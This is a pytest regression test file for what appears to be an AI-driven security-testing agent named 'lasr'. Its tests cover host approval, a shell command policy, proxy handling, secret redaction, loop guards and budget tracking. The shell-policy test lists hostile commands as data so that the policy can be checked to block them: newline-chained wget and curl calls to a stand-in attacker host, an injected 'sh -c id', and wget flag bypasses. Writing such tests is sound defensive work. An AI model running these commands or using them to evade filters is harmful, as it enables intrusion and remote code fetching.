"""Regression tests for gate, network, codemode, LLM and loop fixes."""
from __future__ import annotations

import hashlib
import json
import threading
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

import pytest

from lasr.codemode_child import EXPOSED_TOOL_NAMES
from lasr.engine import HuntConfig, HuntEngine
from lasr.gate import ExecutionGate, HostRegistry, ShellPolicy
from lasr.knowledge import SourceEntry, SourceIndex
from lasr.llm import LLMError, ScriptedProvider, text_response, tool_call_response
from lasr.sec_ace_adapter import SecAceAdapterSurface
from lasr.store import EventStore
from lasr.tools import HuntScope, ToolExecutor
from lasr.tools_base import CODEMODE_SCHEMA


def test_host_registry_approval_is_scoped_to_run(tmp_path):
    store = EventStore(tmp_path / "db.sqlite")
    try:
        run1 = HostRegistry(store, "run-1")
        run1.record_discovered(["api.example.test"])
        run1.approve("api.example.test", "approved for run one")
        assert run1.is_approved("api.example.test")

        run2 = HostRegistry(store, "run-2")
        assert not run2.is_approved("api.example.test")
        assert run2.discovered_hosts() == {}
        assert run2.record_discovered(["api.example.test"]) == ["api.example.test"]

        # CLI/global approvals (run_id=None) remain visible to every run.
        HostRegistry(store, None).approve("global.example.test", "global approval")
        assert run2.is_approved("global.example.test")
    finally:
        store.close()


def test_shell_policy_blocks_newline_chaining_and_wget_bypasses():
    policy = ShellPolicy()
    scope = HuntScope.build("http://127.0.0.1:9999")
    identify = ("X-Bug-Bounty", "Ini-Amin")
    for command in (
        "echo hi\nwget http://evil.example.test/x",
        "echo ok\ncurl http://evil.example.test/",
        "echo ok\nsh -c id",
        "wget -r http://127.0.0.1:9999/",
        "wget --recursive http://127.0.0.1:9999/",
        "wget --exec=header=x http://127.0.0.1:9999/",
        "wget --conf=/tmp/wgetrc http://127.0.0.1:9999/",
    ):
        assert not policy.validate(command, scope, identify).ok, command

    rewritten = policy.validate(
        "wget --head=X-Bug-Bounty:spoofed http://127.0.0.1:9999/a",
        scope, identify)
    assert rewritten.ok, rewritten
    assert rewritten.command.count("X-Bug-Bounty") == 1
    assert "Ini-Amin" in rewritten.command
    assert "--max-redirect=0" in rewritten.command

    assert not ExecutionGate._shell_read_only("cat spill/x\nsh -c id")


def test_http_request_ignores_environment_proxy_when_no_proxy_configured(
        tmp_path, monkeypatch):
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            body = b"direct-ok"
            self.send_response(200)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args):  # noqa: ANN002
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:9")
    monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")
    monkeypatch.setenv("NO_PROXY", "")
    monkeypatch.setenv("no_proxy", "")
    store = EventStore(tmp_path / "db.sqlite")
    try:
        tools = ToolExecutor(
            store=store, run_id="r-proxy-env", workspace=tmp_path / "ws",
            scope=HuntScope.build(base))
        result = tools.execute("http_request", {"method": "GET", "url": base + "/"})
        assert result.get("status") == 200, result
        assert result.get("body") == "direct-ok"
    finally:
        store.close()
        server.shutdown()
        server.server_close()


def test_codemode_exposed_names_match_schema_and_inspect_evidence_works(tmp_path):
    import re
    description = str((CODEMODE_SCHEMA.get("function") or {}).get(
        "description") or "")
    advertised = set(re.findall(r"\b([a-z_][a-z0-9_]*)\(", description))
    assert advertised <= EXPOSED_TOOL_NAMES
    assert "inspect_evidence" in EXPOSED_TOOL_NAMES

    store = EventStore(tmp_path / "db.sqlite")
    try:
        tools = ToolExecutor(
            store=store, run_id="r-cm", workspace=tmp_path / "ws",
            scope=HuntScope.build("http://127.0.0.1:9999"))
        sha = store.put_evidence(b"hello evidence blob", "text/plain", run_id="r-cm")
        code = (
            f"r = inspect_evidence({sha!r}, query='evidence')\n"
            "result = {'content': r.get('content'), 'error': r.get('error')}\n"
        )
        out = tools.execute("execute_code", {"code": code}, {"role": "worker"})
        assert out.get("status") == "ok", out
        assert out["result"]["error"] is None
        assert "evidence blob" in out["result"]["content"]
    finally:
        store.close()


def test_sec_ace_adapter_can_install_source_index(tmp_path):
    store = EventStore(tmp_path / "db.sqlite")
    try:
        tools = ToolExecutor(
            store=store, run_id="r-ace", workspace=tmp_path / "ws",
            scope=HuntScope.build("http://127.0.0.1:9999"),
            approval_mode="allow", source_index=None)
        index = SourceIndex.from_entries([SourceEntry(
            name="demo", bug_class="xss", use="demo", when_used="demo",
            source_url="http://127.0.0.1:9999/demo", sha256="a" * 64,
            attribution="demo")])
        surface = SecAceAdapterSurface(tools, source_index=index)
        assert tools.source_index is index
        assert tools.gate.source_index is index
        out = surface.handle("knowledge_retrieve", {"query": "missing"},
                             {"role": "worker"})
        assert out["label"] == "no_manifest_entry_matched"
    finally:
        store.close()


def test_llm_error_classifies_429_as_transient_rate_limit():
    error = LLMError("slow down", status=429)
    assert error.kind == "rate_limit"
    assert error.retryable is True
    assert error.credential_error is False
    assert LLMError("unauthorized", status=401).credential_error is True
    assert LLMError("server", status=503).kind == "server"


def test_single_engine_stops_on_repeated_tool_loop(tmp_path):
    store = EventStore(tmp_path / "db.sqlite")
    try:
        same_call = tool_call_response(
            "http_request",
            {"method": "GET", "url": "http://127.0.0.1:9/loop"},
            call_id="c")
        provider = ScriptedProvider(responses=[same_call] * 5)
        config = HuntConfig(
            goal="loop test", target="http://127.0.0.1:9",
            workspace=tmp_path / "ws", max_steps=10, loop_guard_repeats=3)
        engine = HuntEngine(provider, store, config)
        summary = engine.run()
        assert summary.status == "loop_detected"
        assert summary.steps <= 4
        rows = store._db.execute(
            "SELECT COUNT(*) FROM events WHERE event_type='hunt.loop_guard'"
        ).fetchone()[0]
        assert rows >= 1
    finally:
        store.close()

def test_http_canary_model_result_and_event_strip_raw_cookies(tmp_path):
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            payload = b"Attention Required! | Cloudflare"
            self.send_response(403)
            self.send_header("CF-Mitigated", "challenge")
            self.send_header("Server", "cloudflare")
            self.send_header("Set-Cookie",
                             "__cf_bm=raw-cookie-secret; Path=/; HttpOnly")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    store = EventStore(tmp_path / "db.sqlite")
    try:
        tools = ToolExecutor(
            store=store, run_id="r-canary", workspace=tmp_path / "ws",
            scope=HuntScope.build(base), approval_mode="allow")
        result = tools.execute("http_request", {
            "method": "GET", "url": base + "/waf"}, {"role": "worker"})
        assert result.get("status") == 403, result
        signals = result.get("_canary") or []
        assert signals
        for signal in signals:
            assert "raw_headers" not in signal
            assert "raw_cookies" not in signal
        rendered = json.dumps(result)
        assert "raw-cookie-secret" not in rendered
        assert "session" not in rendered or "raw-cookie-secret" not in rendered
        raw_events = [e for e in store.list_events(limit=300)
                      if e.event_type == "canary.detected"]
        assert raw_events
        for event in raw_events:
            assert "raw-cookie-secret" not in json.dumps(event.payload)
            for signal in event.payload["signals"]:
                assert "raw_headers" not in signal
                assert "raw_cookies" not in signal
        exchange = json.loads(
            store.get_evidence(result["exchange_evidence_sha256"]))
        assert "raw-cookie-secret" in exchange["response_headers"]["Set-Cookie"]
    finally:
        store.close()
        server.shutdown()
        server.server_close()

def test_inspect_evidence_redacts_exchange_cookie_and_auth_values(tmp_path):
    store = EventStore(tmp_path / "db.sqlite")
    try:
        exchange = {
            "request_headers": {
                "Authorization": "Bearer raw-auth-secret",
                "X-Trace": "trace-keep-visible"},
            "response_headers": {
                "Set-Cookie": "sid=raw-cookie-secret; Path=/; HttpOnly"},
            "raw_cookies": {"set-cookie": "sid=raw-cookie-secret; Path=/"},
        }
        sha = store.put_evidence(
            json.dumps(exchange, sort_keys=True).encode("utf-8"),
            "application/json", run_id="r-inspect", tool="http.exchange")
        tools = ToolExecutor(
            store=store, run_id="r-inspect", workspace=tmp_path / "ws",
            scope=HuntScope.build("http://127.0.0.1:9"),
            approval_mode="allow")
        result = tools.execute("inspect_evidence", {
            "sha256_or_path": sha}, {"role": "worker"})
        content = result.get("content") or ""
        assert "raw-auth-secret" not in content
        assert "raw-cookie-secret" not in content
        assert "[REDACTED]" in content
        assert "trace-keep-visible" in content
    finally:
        store.close()

def test_fetch_source_suppresses_environment_proxy(tmp_path, monkeypatch):
    class Handler(BaseHTTPRequestHandler):
        def do_GET(self):  # noqa: N802
            payload = b"source-body"
            self.send_response(200)
            self.send_header("Content-Type", "text/plain")
            self.send_header("Content-Length", str(len(payload)))
            self.end_headers()
            self.wfile.write(payload)

        def log_message(self, *args):
            pass

    server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()
    base = f"http://127.0.0.1:{server.server_address[1]}"
    monkeypatch.setenv("HTTP_PROXY", "http://127.0.0.1:9")
    monkeypatch.setenv("http_proxy", "http://127.0.0.1:9")
    monkeypatch.setenv("NO_PROXY", "")
    monkeypatch.setenv("no_proxy", "")
    store = EventStore(tmp_path / "db.sqlite")
    try:
        index = SourceIndex.from_entries([SourceEntry(
            name="local", bug_class="xss", use="demo", when_used="demo",
            source_url=base + "/source.txt",
            sha256=hashlib.sha256(b"source-body").hexdigest(),
            attribution="demo")])
        tools = ToolExecutor(
            store=store, run_id="r-fetch", workspace=tmp_path / "ws",
            scope=HuntScope.build(base), approval_mode="allow",
            source_index=index)
        result = tools.execute("fetch_source", {
            "name": "local"}, {"role": "worker"})
        assert result.get("error") is None, result
        assert result.get("verified") is True, result
        assert result.get("byte_length") == len(b"source-body")
    finally:
        store.close()
        server.shutdown()
        server.server_close()

def test_single_engine_proactive_compaction_below_default_budget(tmp_path):
    store = EventStore(tmp_path / "db.sqlite")
    try:
        # Default cap is now late-compaction (320k chars) for prompt-cache
        # discipline; exercise proactive compaction with an explicit cap.
        config = HuntConfig(
            goal="compact test", target="http://127.0.0.1:9",
            workspace=tmp_path / "ws", context_char_budget=24_000,
            proactive_context_cap=24_000)
        engine = HuntEngine(ScriptedProvider(responses=[text_response("ok")]),
                            store, config)
        messages = [
            {"role": "system", "content": "sys"},
            {"role": "user", "content": "goal"},
        ]
        for index in range(45):
            messages.append({
                "role": "tool", "tool_call_id": f"c{index}",
                "content": f"FACT-{index} /api/resource status 200 "
                           + ("x" * 3000)})
        messages.append({"role": "assistant", "content": "done"})
        assert sum(len(json.dumps(m)) for m in messages) > 24_000
        compacted = engine._compact(messages)
        assert sum(len(json.dumps(m)) for m in compacted) <= 24_500
        events = [e for e in store.list_events(limit=100)
                  if e.event_type == "context.compacted"]
        assert events
    finally:
        store.close()

def test_team_worker_credential_error_aborts_with_credential_status(tmp_path):
    from lasr.team import TeamEngine

    def unauthorized(messages, tools):
        raise LLMError("invalid api key", status=401)

    planner = ScriptedProvider(responses=[
        tool_call_response("add_intent", {
            "title": "Auth check", "instruction": "note a fact",
            "reason": "prove credential errors abort the run"}, call_id="p1"),
        text_response("queued"),
    ], model="planner")
    worker = ScriptedProvider(responses=[unauthorized], model="worker")
    store = EventStore(tmp_path / "db.sqlite")
    try:
        config = HuntConfig(
            goal="credential abort", target="http://127.0.0.1:9",
            workspace=tmp_path / "ws", mode="team", workers=1)
        summary = TeamEngine(planner, worker, store, config).run()
        assert summary.status == "credential_error", summary
        assert "invalid api key" in summary.error
    finally:
        store.close()

def test_usage_tracker_marks_surprise_unpriced_response_over_budget(tmp_path):
    from lasr.budget import BudgetLedger
    from lasr.llm import LLMResponse
    from lasr.reliability import PriceTable, UsageTracker

    store = EventStore(tmp_path / "db.sqlite")
    try:
        ledger = BudgetLedger(store)
        prices = PriceTable.from_mapping({"models": {"gpt-4o": {
            "input_per_million": 2.5, "output_per_million": 10.0}}})
        tracker = UsageTracker(
            ledger, "run-surprise", prices, max_cost_usd=0.01, store=store)
        provider = ScriptedProvider(model="gpt-4o")
        reservation = tracker.begin(
            provider, [{"role": "user", "content": "hi"}], None)
        settled = tracker.settle(
            reservation, provider=provider,
            response=LLMResponse(content="ok", input_tokens=10,
                                 output_tokens=2, model="mystery-model"),
            role="worker")
        assert settled["priced"] is False
        assert tracker.over_budget is True
        assert tracker.summary()["unpriced_calls"] == 1
    finally:
        store.close()

def test_module_reachability_audit_classifies_every_module():
    import subprocess
    import sys

    script = Path(__file__).resolve().parents[1] / "scripts" / "module_reachability.py"
    proc = subprocess.run(
        [sys.executable, str(script), "--json", "--strict"],
        check=True, capture_output=True, text=True)
    data = json.loads(proc.stdout)
    assert data["module_count"] > 50
    assert data["unclassified"] == []
    assert data["stale_classifications"] == []
    assert "cli" in data["reachable"]
